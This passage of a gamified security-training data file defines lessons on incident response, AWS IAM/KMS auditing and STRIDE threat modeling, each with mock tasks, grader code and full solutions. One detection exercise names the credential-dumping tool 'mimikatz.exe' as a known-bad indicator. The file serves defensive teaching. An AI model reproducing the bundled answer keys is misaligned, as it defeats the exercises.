      { title: "Plaso / log2timeline", url: "https://plaso.readthedocs.io/en/latest/" },
      { title: "SANS — Incident handling", url: "https://www.sans.org/cyber-security-courses/hacker-techniques-incident-handling/" },
      { title: "NIST SP 800-61r2 — Incident Handling Guide", url: "https://csrc.nist.gov/pubs/sp/800/61/r2/final" },
    ],
    story: `🧭 First move in any investigation: order the events. A timeline turns chaos into a story.`,
    concept: `Sort by a key with <code>sorted(..., key=...)</code>:
<pre>ordered = sorted(events, key=lambda e: e["ts"])</pre>`,
    task: `From <code>siem</code> events, build <code>timeline</code> — event ids ordered by <code>ts</code> (expect <code>[1,2,3,4,5,6,7,8,9,10]</code>).`,
    starter: `# order event ids by timestamp\n`,
    check: `
if 'timeline' not in globals():
    _feedback = "Create timeline."
elif list(timeline) == [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]:
    _passed = True; _feedback = "Timeline reconstructed — the backbone of every investigation. 🧭"
else:
    _feedback = f"Expected ids 1..10 ordered by ts, got {timeline}."
`,
    hints: ["Sort events by e['ts'].", "Sort the events by their timestamp, then pull out each id in that order."],
    solution: `timeline = [e["id"] for e in sorted(siem.list_events(), key=lambda e: e["ts"])]\nprint(timeline)`,
  },
  {
    id: "l78", world: "w16", title: "Scope the Blast Radius", xp: 130,
    deepDive: `Before you contain, you must <b>scope</b>: which hosts, accounts, and data are involved? Pivot on an indicator to pull everything related:
<pre>pc1_users = sorted({e["user"] for e in events if e["host"] == "PC1"})</pre>
<p>Scoping prevents two failures: containing too little (attacker persists elsewhere) or too much (needless outage). You iterate — each new indicator (a user, IP, hash) expands the picture.</p>`,
    examples: [
      `<b>Pivot on a host:</b> all users/processes seen on a compromised host.`,
      `<b>Pivot chain:</b> host → the accounts used there → other hosts those accounts touched → ...`,
    ],
    pitfalls: [
      `Under-scoping leaves attacker footholds; over-scoping takes down unaffected systems.`,
      `Stopping at the first indicator — real scoping iterates across users, hosts, IPs, and hashes.`,
      `Scoping only from one data source misses lateral movement visible in another.`,
    ],
    why: `Scoping is the judgment-heavy core of IR. "How do you determine blast radius?" → pivot on indicators across data sources, iteratively — is the senior answer.`,
    keyPoints: [
      "Scope = identify all affected hosts/accounts/data before acting.",
      "Pivot on indicators and iterate; one isn't enough.",
      "Balance under- vs over-containment.",
    ],
    references: [
      { title: "NIST SP 800-61r2 — Incident handling guide", url: "https://csrc.nist.gov/pubs/sp/800/61/r2/final" },
      { title: "MITRE ATT&CK — Lateral Movement", url: "https://attack.mitre.org/tactics/TA0008/" },
    ],
    story: `When a host is implicated, pull everything that happened on it to understand the scope.`,
    concept: `Filter events by host and collect the distinct users involved.`,
    task: `For compromised host <code>"PC1"</code>, build <code>pc1_users</code> — the distinct users seen in events on PC1 (expect <code>['alice']</code>).`,
    starter: `# who acted on host PC1?\n`,
    check: `
if 'pc1_users' not in globals():
    _feedback = "Create pc1_users."
elif sorted(pc1_users) == ["alice"]:
    _passed = True; _feedback = "Scoped the host to its actors — containment starts here. 🎯"
else:
    _feedback = f"Expected ['alice'], got {pc1_users}."
`,
    hints: ["Filter events where e['host']=='PC1'.", "Use a set of users to dedupe.", "Gather the users seen on that host into a set to dedupe, then sort."],
    solution: `pc1_users = sorted({e["user"] for e in siem.list_events() if e["host"] == "PC1"})\nprint(pc1_users)`,
  },
  {
    id: "l79", world: "w16", title: "Extract IOCs", xp: 130,
    deepDive: `<b>Indicators of compromise</b> extracted from one incident let you hunt for the same attacker everywhere else:
<pre>iocs = sorted({e["name"] for e in events
               if e["type"]=="process" and e["name"] in KNOWN_BAD_PROCESSES})</pre>
<p>IOCs (hashes, IPs, domains, tool names) are tactical and short-lived. Higher up the "pyramid of pain" are TTPs — behaviors that are far costlier for an attacker to change.</p>`,
    examples: [
      `<b>Collect indicators:</b> the malicious process names/hashes/IPs seen in this incident.`,
      `<b>Sweep the fleet:</b> feed the IOCs to EDR/SIEM to find every other host that saw them.`,
    ],
    pitfalls: [
      `IOCs are easily changed (new hash/IP per campaign) — don't rely on them alone; hunt TTPs too.`,
      `Sharing IOCs without context (when/where/confidence) causes false positives downstream.`,
      `Stale IOC feeds generate noise — expire/age them.`,
    ],
    why: `IOC extraction + the "pyramid of pain" (IOCs cheap to change, TTPs costly) is core threat-hunting knowledge and a common interview topic.`,
    keyPoints: [
      "Extract IOCs to hunt the same attacker elsewhere.",
      "IOCs are tactical/short-lived; TTPs are more durable.",
      "Share with context; expire stale indicators.",
    ],
    references: [
      { title: "David Bianco — The Pyramid of Pain", url: "https://detect-respond.blogspot.com/2013/03/the-pyramid-of-pain.html" },
      { title: "CrowdStrike — Indicators of Compromise", url: "https://www.crowdstrike.com/en-us/cybersecurity-101/threat-intelligence/indicators-of-compromise-ioc/" },
      { title: "NIST SP 800-61r2 — Incident Handling Guide", url: "https://csrc.nist.gov/pubs/sp/800/61/r2/final" },
    ],
    story: `Pull indicators of compromise from the evidence so you can hunt for them everywhere else.`,
    concept: `Indicators here are the malicious process names seen in events (matched against <code>KNOWN_BAD_PROCESSES</code>).`,
    task: `Build <code>iocs</code> — sorted distinct known-bad process names observed (expect <code>['mimikatz.exe']</code>).`,
    starter: `# extract known-bad process IOCs\n`,
    check: `
if 'iocs' not in globals():
    _feedback = "Create iocs."
elif sorted(iocs) == ["mimikatz.exe"]:
    _passed = True; _feedback = "IOCs extracted — now you can sweep the whole fleet for them. 🧬"
else:
    _feedback = f"Expected ['mimikatz.exe'], got {iocs}."
`,
    hints: ["Process events whose name is in KNOWN_BAD_PROCESSES.", "Collect the distinct process names that match the known-bad set, sorted."],
    solution: `iocs = sorted({e["name"] for e in siem.list_events() if e["type"] == "process" and e["name"] in KNOWN_BAD_PROCESSES})\nprint(iocs)`,
  },
  {
    id: "l80", world: "w16", title: "Decide Containment", xp: 140,
    deepDive: `<b>Containment</b> stops the spread while you preserve evidence. Decide the set to isolate by unioning everything implicated:
<pre>isolate = sorted(malware_hosts | compromised_login_hosts)</pre>
<p>Containment comes <i>before</i> eradication: isolate the host (network quarantine), disable the account, block the C2 — but capture volatile evidence (memory) first, and avoid tipping off a sophisticated attacker prematurely.</p>`,
    examples: [
      `<b>Union the sources:</b> hosts running malware + hosts of compromised logins → the isolation list.`,
      `<b>Action:</b> EDR network-contain the hosts, disable the accounts, blackhole the C2 domain/IP.`,
    ],
    pitfalls: [
      `Wiping/rebuilding before capturing memory destroys forensic evidence — contain, collect, then eradicate.`,
      `Over-containment (isolating critical prod) can be worse than the incident — weigh business impact.`,
      `Noisy containment can alert an advanced adversary to burn access or detonate — coordinate timing.`,
    ],
    why: `"Contain vs eradicate — what first, and why?" is a staple IR question. Contain-first (preserve evidence, stop spread), measured against business impact, is the expected answer.`,
    keyPoints: [
      "Containment stops spread and precedes eradication.",
      "Capture volatile evidence (memory) before wiping.",
      "Weigh business impact; mind tipping off the adversary.",
    ],
    references: [
      { title: "NIST SP 800-61r2 — Containment/Eradication/Recovery", url: "https://csrc.nist.gov/pubs/sp/800/61/r2/final" },
      { title: "CISA — Incident response playbooks", url: "https://www.cisa.gov/resources-tools/resources/federal-government-cybersecurity-incident-and-vulnerability-response-playbooks" },
    ],
    story: `Containment = which hosts to isolate right now. Pull in both malware hosts AND hosts of compromised accounts.`,
    concept: `Union two sets:
<pre>isolate = malware_hosts | compromised_login_hosts</pre>`,
    task: `Build <code>isolate</code> — sorted hosts that either ran known-bad malware OR hosted a brute-forced-then-successful login (expect <code>['PC1', 'PC2']</code>).`,
    starter: `from collections import Counter\n\n# hosts to isolate: malware hosts + compromised-login hosts\n`,
    check: `
if 'isolate' not in globals():
    _feedback = "Create isolate."
elif sorted(isolate) == ["PC1", "PC2"]:
    _passed = True; _feedback = "Containment scope set — PC2 (malware) and PC1 (compromised login). 🧱"
else:
    _feedback = f"Expected ['PC1','PC2'], got {isolate}. (PC2 ran mimikatz; alice was brute-forced then logged in on PC1.)"
`,
    hints: [
      "Malware hosts: process events in KNOWN_BAD_PROCESSES.",
      "Compromised: users with >=5 fails AND a success; take their success host.",
      "Union the two host sets and sort.",
    ],
    solution: `from collections import Counter\nevents = siem.list_events()\nmalware_hosts = {e["host"] for e in events if e["type"] == "process" and e["name"] in KNOWN_BAD_PROCESSES}\nfails = Counter(e["user"] for e in events if e["type"] == "login" and e["result"] == "fail")\ncompromised_hosts = {e["host"] for e in events if e["type"] == "login" and e["result"] == "success" and fails[e["user"]] >= 5}\nisolate = sorted(malware_hosts | compromised_hosts)\nprint(isolate)`,
  },
  {
    id: "l81", world: "w16", title: "BOSS: Incident Report", xp: 300,
    deepDive: `The capstone assembles the investigation into one structured report leadership and responders can act on:
<pre>def incident_report(events):
    return {
        "events": len(events),                 # scale
        "iocs": [...],                          # hunt elsewhere
        "compromised_users": [...],             # who
        "isolate": [...],                       # containment set
    }</pre>
<p>A good report answers <b>what happened, scope, impact, and actions</b> — concise, factual, timestamped — and feeds the post-incident review.</p>`,
    examples: [
      `<b>Machine + human:</b> the dict drives automation (isolate these hosts) and summarizes for a human write-up.`,
      `<b>Metrics:</b> capture detection time, dwell time, and MTTR to drive improvement.`,
    ],
    pitfalls: [
      `Blame or speculation in a report erodes trust — stick to evidence and timestamps.`,
      `No actions/owners means nothing changes after — every finding needs a follow-up.`,
      `Skipping the blameless post-mortem means the same incident recurs.`,
    ],
    why: `Producing a crisp, actionable incident report (what/scope/impact/actions + metrics) is a senior skill and a common "walk me through your IR write-up" prompt.`,
    keyPoints: [
      "Report = what happened, scope, impact, actions — factual and timestamped.",
      "Drives both automation and the human write-up.",
      "Capture dwell time/MTTR and run a blameless post-mortem.",
    ],
    references: [
      { title: "NIST SP 800-61r2 — Post-incident activity", url: "https://csrc.nist.gov/pubs/sp/800/61/r2/final" },
      { title: "Google SRE — Postmortem culture", url: "https://sre.google/sre-book/postmortem-culture/" },
    ],
    story: `🏆 Final boss of the whole curriculum. Produce a complete incident report: timeline length, IOCs, compromised users, and containment list — the artifact you hand to leadership.`,
    concept: `Assemble everything you've built:
<pre>def incident_report(events):
    ... timeline, iocs, compromised users, hosts to isolate ...
    return {"events": N, "iocs": [...], "compromised_users": [...], "isolate": [...]}</pre>`,
    task: `Write <code>incident_report(events)</code> returning <code>events</code> (count), <code>iocs</code> (sorted), <code>compromised_users</code> (sorted), and <code>isolate</code> (sorted hosts). Call it into <code>report</code>.`,
    starter: `from collections import Counter\n\n# define incident_report(events); then report = incident_report(siem.list_events())\n`,
    check: `
if 'incident_report' not in globals() or not callable(incident_report):
    _feedback = "Define incident_report(events)."
else:
    _r = globals().get("report")
    _ok = (isinstance(_r, dict)
           and _r.get("events") == 10
           and sorted(_r.get("iocs", [])) == ["mimikatz.exe"]
           and sorted(_r.get("compromised_users", [])) == ["alice"]
           and sorted(_r.get("isolate", [])) == ["PC1", "PC2"])
    if _ok:
        _passed = True; _feedback = "🏆 FINAL BOSS DEFEATED. A full incident report from raw events — timeline, IOCs, scope, containment. You've completed the curriculum. Go ace that interview. 🎓"
    else:
        _feedback = f"Report needs events=10, iocs=['mimikatz.exe'], compromised_users=['alice'], isolate=['PC1','PC2']. Got {_r}."
`,
    hints: [
      "Reuse your earlier pieces: IOCs, compromised users (>=5 fails + success), isolate hosts.",
      "events = len(the event list).",
      'Return a dict with keys events / iocs / compromised_users / isolate (lists sorted).',
    ],
    solution: `from collections import Counter\n\ndef incident_report(events):\n    fails = Counter(e["user"] for e in events if e["type"] == "login" and e["result"] == "fail")\n    compromised = sorted({e["user"] for e in events if e["type"] == "login" and e["result"] == "success" and fails[e["user"]] >= 5})\n    iocs = sorted({e["name"] for e in events if e["type"] == "process" and e["name"] in KNOWN_BAD_PROCESSES})\n    malware_hosts = {e["host"] for e in events if e["type"] == "process" and e["name"] in KNOWN_BAD_PROCESSES}\n    comp_hosts = {e["host"] for e in events if e["type"] == "login" and e["result"] == "success" and fails[e["user"]] >= 5}\n    return {"events": len(events), "iocs": iocs, "compromised_users": compromised, "isolate": sorted(malware_hosts | comp_hosts)}\n\nreport = incident_report(siem.list_events())\nprint(report)`,
  },

  /* ================= WORLD 17: IAM & KMS DEEP-DIVE ================= */
  {
    id: "l82", world: "w17", title: "Keys Without Rotation", xp: 120,
    deepDive: `KMS encryption keys should rotate automatically so no single key version protects too much data for too long. Audit for keys with rotation disabled:
<pre>no_rotation = [k["id"] for k in aws.list_keys() if not k["rotation"]]</pre>
<p>AWS KMS automatic rotation generates new <b>backing material</b> yearly while keeping the same key ID, so old ciphertext still decrypts — rotation is transparent to apps.</p>`,
    examples: [
      `<b>Find gaps:</b> list keys where <code>rotation</code> is False.`,
      `<b>Enable:</b> one API call turns on annual rotation; old data remains decryptable.`,
    ],
    pitfalls: [
      `Imported key material and some asymmetric keys don't support automatic rotation — plan manual rotation for those.`,
      `Rotation limits per-version exposure but doesn't help if the <b>key policy</b> is too open (next lessons).`,
      `Rotating the key ≠ re-encrypting old data; that's a separate backfill if required.`,
    ],
    why: `Crypto key lifecycle is a compliance staple (CIS/PCI). "Is key rotation enabled?" is a routine audit check; knowing it's transparent (same key ID) is the detail.`,
    keyPoints: [
      "Audit for KMS keys with automatic rotation off.",
      "Rotation is transparent — same key ID, old data still decrypts.",
      "Rotation ≠ re-encryption; imported/asymmetric keys differ.",
    ],
    references: [
      { title: "AWS — Rotating KMS keys", url: "https://docs.aws.amazon.com/kms/latest/developerguide/rotate-keys.html" },
      { title: "CIS AWS Foundations Benchmark", url: "https://www.cisecurity.org/benchmark/amazon_web_services" },
      { title: "AWS — IAM security best practices", url: "https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html" },
    ],
    story: `🔐 The <code>aws</code> client now exposes KMS keys and IAM users. Encryption keys should auto-rotate — find the ones that don't.`,
    concept: `<pre>for k in aws.list_keys():
    k["id"], k["rotation"], k["public"]
aws.enable_key_rotation(key_id)
aws.list_users()   # each: name, mfa, admin</pre>`,
    task: `Build <code>no_rotation</code> — ids of KMS keys where <code>rotation</code> is False (expect <code>['key-backups', 'key-legacy']</code>).`,
    starter: `# find KMS keys without rotation\n`,
    check: `
if 'no_rotation' not in globals():
    _feedback = "Create no_rotation."
elif sorted(no_rotation) == ["key-backups", "key-legacy"]:
    _passed = True; _feedback = "Non-rotating keys found — a standard crypto hygiene finding. 🔐"
else:
    _feedback = f"Expected ['key-backups','key-legacy'], got {no_rotation}."
`,
    hints: ["Filter on not k['rotation'].", "Collect the ids of keys whose rotation flag is off."],
    solution: `no_rotation = [k["id"] for k in aws.list_keys() if not k["rotation"]]\nprint(no_rotation)`,
  },
  {
    id: "l83", world: "w17", title: "Turn On Rotation", xp: 120,
    deepDive: `Remediate the audit: enable automatic rotation on every key that lacks it.
<pre>for k in aws.list_keys():
    if not k["rotation"]:
        aws.enable_key_rotation(k["id"])</pre>
<p>Even better than remediating after the fact: make rotation the <b>default</b> via organization policy / IaC guardrails so new keys are born compliant.</p>`,
    examples: [
      `<b>Remediate all:</b> after the loop, no key has rotation off.`,
      `<b>Prevent drift:</b> a Config rule / SCP flags or blocks keys created without rotation.`,
    ],
    pitfalls: [
      `Skipping keys that can't auto-rotate (imported material) — handle those with a manual schedule.`,
      `Remediation without prevention means findings reappear on the next new key.`,
      `Assume rotation fixes exposure — it doesn't if the key policy is open.`,
    ],
    why: `"Detect and remediate, then prevent" is the arc interviewers want. Making rotation the default via guardrails (not just fixing today) is the mature step.`,
    keyPoints: [
      "Enable rotation on all non-rotating keys.",
      "Make it the default via IaC/Config/SCP guardrails.",
      "Handle non-rotatable keys with a manual schedule.",
    ],
    references: [
      { title: "AWS Config — Managed rules (cmk rotation)", url: "https://docs.aws.amazon.com/config/latest/developerguide/cmk-backing-key-rotation-enabled.html" },
      { title: "AWS — Rotating KMS keys", url: "https://docs.aws.amazon.com/kms/latest/developerguide/rotate-keys.html" },
      { title: "AWS — IAM security best practices", url: "https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html" },
    ],
    story: `Remediate: enable automatic rotation on every key that lacks it.`,
    concept: `<pre>for k in aws.list_keys():
    if not k["rotation"]:
        aws.enable_key_rotation(k["id"])</pre>`,
    task: `Enable rotation on all keys currently missing it. Afterwards every key must have rotation on.`,
    starter: `# enable rotation where missing\n`,
    check: `
_left = [k["id"] for k in aws.list_keys() if not k["rotation"]]
if not _left:
    _passed = True; _feedback = "All keys now auto-rotate. 🔄"
else:
    _feedback = f"Still not rotating: {_left}. Loop and call aws.enable_key_rotation(id)."
`,
    hints: ["Loop the keys.", "Inside the loop, enable rotation on any key that lacks it."],
    solution: `for k in aws.list_keys():\n    if not k["rotation"]:\n        aws.enable_key_rotation(k["id"])\nprint("rotation enabled")`,
  },
  {
    id: "l84", world: "w17", title: "Over-Shared Keys", xp: 130,
    deepDive: `Encryption only protects data if <b>few</b> principals can use the key. A key policy that grants usage broadly (<code>Principal: "*"</code> or whole-account/cross-account access) undermines the encryption entirely:
<pre>public_keys = [k["id"] for k in aws.list_keys() if k["public"]]</pre>
<p>In AWS, using a key requires permission in <b>both</b> the key policy and IAM — but an over-broad key policy can make the key usable far too widely. Audit key policies, not just IAM.</p>`,
    examples: [
      `<b>Flag over-sharing:</b> keys whose policy is world/broadly accessible.`,
      `<b>Tighten:</b> scope <code>kms:Decrypt</code> to the specific roles that genuinely need it.`,
    ],
    pitfalls: [
      `Reviewing IAM but not the <b>key policy</b> misses the real exposure — KMS access is governed by both.`,
      `Cross-account grants are easy to forget and widen blast radius.`,
      `"Encrypted at rest" on a report means little if everyone can decrypt.`,
    ],
    why: `"Our data is KMS-encrypted" is only as strong as the key policy. Auditing <i>who can use the key</i> (not just that encryption is on) is the senior cloud-security insight.`,
    keyPoints: [
      "Encryption strength = how few principals can use the key.",
      "KMS access = key policy AND IAM — audit both.",
      "Watch cross-account and wildcard key-policy grants.",
    ],
    references: [
      { title: "AWS — Key policies in KMS", url: "https://docs.aws.amazon.com/kms/latest/developerguide/key-policies.html" },
      { title: "AWS — KMS best practices", url: "https://docs.aws.amazon.com/kms/latest/developerguide/best-practices.html" },
      { title: "AWS — IAM security best practices", url: "https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html" },
    ],
    story: `A KMS key whose policy allows everyone to use it undoes the encryption. Flag them.`,
    concept: `The <code>public</code> flag means the key policy grants usage broadly (e.g., Principal <code>*</code>).`,
    task: `Build <code>public_keys</code> — ids of keys where <code>public</code> is True (expect <code>['key-legacy']</code>).`,
    starter: `# find over-shared KMS keys\n`,
    check: `
if 'public_keys' not in globals():
    _feedback = "Create public_keys."
elif sorted(public_keys) == ["key-legacy"]:
    _passed = True; _feedback = "Over-shared key caught — tighten that key policy. 🗝️"
else:
    _feedback = f"Expected ['key-legacy'], got {public_keys}."
`,
    hints: ["Filter on k['public'].", "Collect the ids of keys whose public flag is set."],
    solution: `public_keys = [k["id"] for k in aws.list_keys() if k["public"]]\nprint(public_keys)`,
  },
  {
    id: "l85", world: "w17", title: "Admins Without MFA", xp: 140,
    deepDive: `A privileged account without MFA is the softest, highest-value target in the environment — a single phished password owns everything:
<pre>admins_no_mfa = [u["name"] for u in aws.list_users()
                 if u["admin"] and not u["mfa"]]</pre>
<p>Enforce MFA on all users (phishing-resistant FIDO2/passkeys for admins), and prefer <b>short-lived role assumption</b> over standing admin access.</p>`,
    examples: [
      `<b>Highest-priority fix:</b> admin AND no MFA → remediate first.`,
      `<b>Go further:</b> just-in-time elevation (assume an admin role for an hour) beats permanent admin even with MFA.`,
    ],
    pitfalls: [
      `SMS/TOTP MFA is better than none but phishable — admins should use FIDO2/passkeys.`,
      `The <b>root</b>/break-glass account is the ultimate target — MFA it, lock it away, and alert on any use.`,
      `Service accounts can't do interactive MFA — use workload identity/roles, not human-style creds.`,
    ],
    why: `MFA on privileged accounts is the single highest-impact identity control. "How do you secure admin access?" → MFA (phishing-resistant) + JIT elevation + protect root is the complete answer.`,
    keyPoints: [
      "Admin without MFA = top-priority fix.",
      "Phishing-resistant MFA (FIDO2) for admins; protect root.",
      "Prefer short-lived JIT role assumption over standing admin.",
    ],
    references: [
      { title: "AWS — MFA in IAM", url: "https://docs.aws.amazon.com/IAM/latest/UserGuide/id_credentials_mfa.html" },
      { title: "CISA — Phishing-resistant MFA", url: "https://www.cisa.gov/resources-tools/resources/implementing-phishing-resistant-mfa" },
      { title: "AWS — IAM security best practices", url: "https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html" },
    ],
    story: `A privileged account without MFA is the softest target in the account. Find them.`,
    concept: `Combine two conditions: admin AND no MFA.`,
    task: `Build <code>admins_no_mfa</code> — names of IAM users who are <code>admin</code> but have <code>mfa</code> False (expect <code>['root-ops']</code>).`,
    starter: `# privileged users missing MFA\n`,
    check: `
if 'admins_no_mfa' not in globals():
    _feedback = "Create admins_no_mfa."
elif sorted(admins_no_mfa) == ["root-ops"]:
    _passed = True; _feedback = "Privileged + no MFA flagged — the highest-priority IAM fix. 🚨"
else:
    _feedback = f"Expected ['root-ops'], got {admins_no_mfa}."
`,
    hints: ["Condition: u['admin'] and not u['mfa'].", "Keep users who are admins AND lack MFA."],
    solution: `admins_no_mfa = [u["name"] for u in aws.list_users() if u["admin"] and not u["mfa"]]\nprint(admins_no_mfa)`,
  },
  {
    id: "l86", world: "w17", title: "BOSS: IAM/KMS Posture", xp: 280,
    deepDive: `The capstone audits identity + crypto posture in one pass and remediates the safe item (key rotation):
<pre>def iam_kms_audit(aws):
    no_rot   = sorted(k["id"] for k in aws.list_keys() if not k["rotation"])
    public   = sorted(k["id"] for k in aws.list_keys() if k["public"])
    wildcard = sorted(p["name"] for p in aws.list_policies()
                      if any("*" in a for a in p["actions"]))
    admins   = sorted(u["name"] for u in aws.list_users()
                      if u["admin"] and not u["mfa"])
    for k in aws.list_keys():
        aws.enable_key_rotation(k["id"])
    return {"no_rotation": no_rot, "public_keys": public,
            "wildcard_policies": wildcard, "admins_no_mfa": admins}</pre>`,
    examples: [
      `<b>One report:</b> non-rotating keys + over-shared keys + wildcard IAM + admins without MFA.`,
      `<b>Safe auto-fix:</b> enable rotation everywhere; leave policy/MFA changes for reviewed remediation.`,
    ],
    pitfalls: [
      `Auto-detaching wildcard policies or forcing MFA blindly can lock people out — those need review, unlike rotation.`,
      `Capture findings before remediating for the audit record.`,
      `A point-in-time audit misses drift — run continuously.`,
    ],
    why: `IAM + KMS are the identity and crypto backbone of cloud security. A posture scan that reports all four and safely auto-fixes rotation is exactly a senior cloud-security deliverable.`,
    keyPoints: [
      "Audit identity + crypto posture together, report all findings.",
      "Auto-fix only safe items (rotation); gate risky changes.",
      "Run continuously to catch drift.",
    ],
    references: [
      { title: "AWS — IAM best practices", url: "https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html" },
      { title: "AWS — KMS best practices", url: "https://docs.aws.amazon.com/kms/latest/developerguide/best-practices.html" },
    ],
    story: `🏆 Write the IAM/KMS posture scan: report non-rotating keys, over-shared keys, wildcard IAM policies, and admins without MFA — then remediate the key rotation.`,
    concept: `Collect findings, then fix rotation:
<pre>def iam_kms_audit(aws):
    no_rot = sorted(k["id"] for k in aws.list_keys() if not k["rotation"])
    public = sorted(k["id"] for k in aws.list_keys() if k["public"])
    wildcard = sorted(p["name"] for p in aws.list_policies()
                      if any("*" in a for a in p["actions"]))
    admins = sorted(u["name"] for u in aws.list_users() if u["admin"] and not u["mfa"])
    for k in aws.list_keys():
        aws.enable_key_rotation(k["id"])
    return {"no_rotation": no_rot, "public_keys": public,
            "wildcard_policies": wildcard, "admins_no_mfa": admins}</pre>`,
    task: `Write <code>iam_kms_audit(aws)</code> returning those four sorted lists and enabling rotation on all keys. Call it into <code>report</code>.`,
    starter: `# define iam_kms_audit(aws); then report = iam_kms_audit(aws)\n`,
    check: `
if 'iam_kms_audit' not in globals() or not callable(iam_kms_audit):
    _feedback = "Define iam_kms_audit(aws)."
else:
    _r = globals().get("report")
    _left = [k["id"] for k in aws.list_keys() if not k["rotation"]]
    if (isinstance(_r, dict)
            and sorted(_r.get("no_rotation", [])) == ["key-backups", "key-legacy"]
            and sorted(_r.get("public_keys", [])) == ["key-legacy"]
            and sorted(_r.get("wildcard_policies", [])) == ["AdminLegacy", "BackupSvc"]
            and sorted(_r.get("admins_no_mfa", [])) == ["root-ops"]
            and not _left):
        _passed = True; _feedback = "🏆 BOSS DEFEATED. A full IAM/KMS posture audit with remediation. You're interview-ready."
    else:
        _feedback = f"Need no_rotation, public_keys, wildcard_policies, admins_no_mfa + all keys rotating. Got {_r}, still non-rotating={_left}."
`,
    hints: [
      "Collect the four finding lists first (before remediating).",
      "wildcard policies: any('*' in a for a in p['actions']); admins: admin and not mfa.",
      "Then enable rotation on every key and return the dict.",
    ],
    solution: `def iam_kms_audit(aws):\n    no_rot = sorted(k["id"] for k in aws.list_keys() if not k["rotation"])\n    public = sorted(k["id"] for k in aws.list_keys() if k["public"])\n    wildcard = sorted(p["name"] for p in aws.list_policies() if any("*" in a for a in p["actions"]))\n    admins = sorted(u["name"] for u in aws.list_users() if u["admin"] and not u["mfa"])\n    for k in aws.list_keys():\n        aws.enable_key_rotation(k["id"])\n    return {"no_rotation": no_rot, "public_keys": public, "wildcard_policies": wildcard, "admins_no_mfa": admins}\n\nreport = iam_kms_audit(aws)\nprint(report)`,
  },

  /* ================= WORLD 18: THREAT MODELING ================= */
  {
    id: "l87", world: "w18", title: "Spoofing Risk", xp: 120,
    deepDive: `<b>STRIDE</b> is a threat-modeling framework — six threat classes, each countered by a control. First letter: <b>S</b>poofing (pretending to be someone/something else), countered by <b>authentication</b>.
<pre>spoofing = [c["name"] for c in components if not c["authenticated"]]</pre>
<p>You model the system as components with security properties, then flag which are exposed to each STRIDE threat. A component lacking authentication can be impersonated.</p>`,
    examples: [
      `<b>Flag unauthenticated:</b> any component without authentication is spoofable.`,
      `<b>Controls:</b> mutual TLS between services, signed tokens, verified identities close spoofing gaps.`,
    ],
    pitfalls: [
      `"Public" endpoints still need to authenticate <i>actions</i> that matter — unauthenticated ≠ automatically fine.`,
      `Authentication isn't authorization (that's Elevation) — a component can authenticate yet over-permit.`,
      `Modeling at the wrong granularity (too coarse) hides boundary-crossing threats.`,
    ],
    why: `STRIDE is the most common threat-modeling framework in interviews and design reviews. Mapping each letter to a control (Spoofing→auth) is the structured thinking they look for.`,
    keyPoints: [
      "STRIDE = 6 threat classes, each with a counter-control.",
      "Spoofing is countered by authentication.",
      "Model components + properties, then flag exposures.",
    ],
    references: [
      { title: "Microsoft — The STRIDE threat model", url: "https://learn.microsoft.com/en-us/azure/security/develop/threat-modeling-tool-threats" },
      { title: "OWASP — Threat Modeling", url: "https://owasp.org/www-community/Threat_Modeling" },
    ],
    story: `🧩 Threat modeling with STRIDE. Each component in <code>components</code> has security attributes — flag the ones open to each threat. Start with Spoofing (missing authentication).`,
    concept: `<b>S</b>poofing is countered by <b>authentication</b>. A component with <code>authenticated=False</code> is exposed to identity spoofing.
<pre>for c in components:
    c["name"], c["authenticated"], c["encrypted"], c["validates_input"], c["logs"]</pre>`,
    task: `Build <code>spoofing</code> — names of components where <code>authenticated</code> is False (expect <code>['legacy-admin', 'public-cdn']</code>).`,
    starter: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\n# spoofing = components lacking authentication\n`,
    check: `
if 'spoofing' not in globals():
    _feedback = "Create spoofing."
elif sorted(spoofing) == ["legacy-admin", "public-cdn"]:
    _passed = True; _feedback = "Spoofing exposure mapped — authentication is the control. 🧩"
else:
    _feedback = f"Expected ['legacy-admin','public-cdn'], got {spoofing}."
`,
    hints: ["Filter not c['authenticated'].", "Collect components that are not authenticated — those carry the spoofing risk."],
    solution: `components = [\n    {"name": "login-api", "authenticated": True, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "legacy-admin", "authenticated": False, "encrypted": False, "validates_input": False, "logs": False},\n    {"name": "public-cdn", "authenticated": False, "encrypted": True, "validates_input": True, "logs": True},\n    {"name": "payment-svc", "authenticated": True, "encrypted": True, "validates_input": False, "logs": True},\n]\n\nspoofing = [c["name"] for c in components if not c["authenticated"]]\nprint(spoofing)`,
  },
  {
    id: "l88", world: "w18", title: "Tampering & Disclosure", xp: 120,
    deepDive: `STRIDE's <b>T</b>ampering (unauthorized modification) and <b>I</b>nformation disclosure (unauthorized reading) are both addressed by <b>encryption + integrity</b> — in transit (TLS) and at rest.
<pre>unencrypted = [c["name"] for c in components if not c["encrypted"]]</pre>
<p>Encryption gives confidentiality (anti-disclosure); integrity checks (HMAC, signatures, TLS) give anti-tampering. A component moving data unencrypted is exposed to both.</p>`,
    examples: [
      `<b>Flag plaintext:</b> components without encryption are open to eavesdropping and modification.`,
      `<b>Controls:</b> TLS in transit, encryption at rest, signed messages / checksums for integrity.`,
    ],
    pitfalls: [
      `Encryption gives confidentiality but not integrity by itself — use authenticated encryption (AEAD) or add a signature/MAC.`,
      `Encrypting in transit but leaving data plaintext at rest (or in logs/backups) still leaks.`,
      `Integrity without authentication of the signer is meaningless — tie it to a trusted key.`,
    ],
    why: `Confidentiality vs integrity (and that encryption alone isn't integrity) is a classic crypto/design nuance interviewers probe. STRIDE ties each to a concrete control.`,
    keyPoints: [
      "Tampering ↔ integrity; Disclosure ↔ confidentiality.",
      "Encrypt in transit AND at rest; cover logs/backups.",
      "Use AEAD or add a MAC/signature for integrity.",
    ],
    references: [
      { title: "OWASP — Transport Layer Security Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Transport_Layer_Security_Cheat_Sheet.html" },
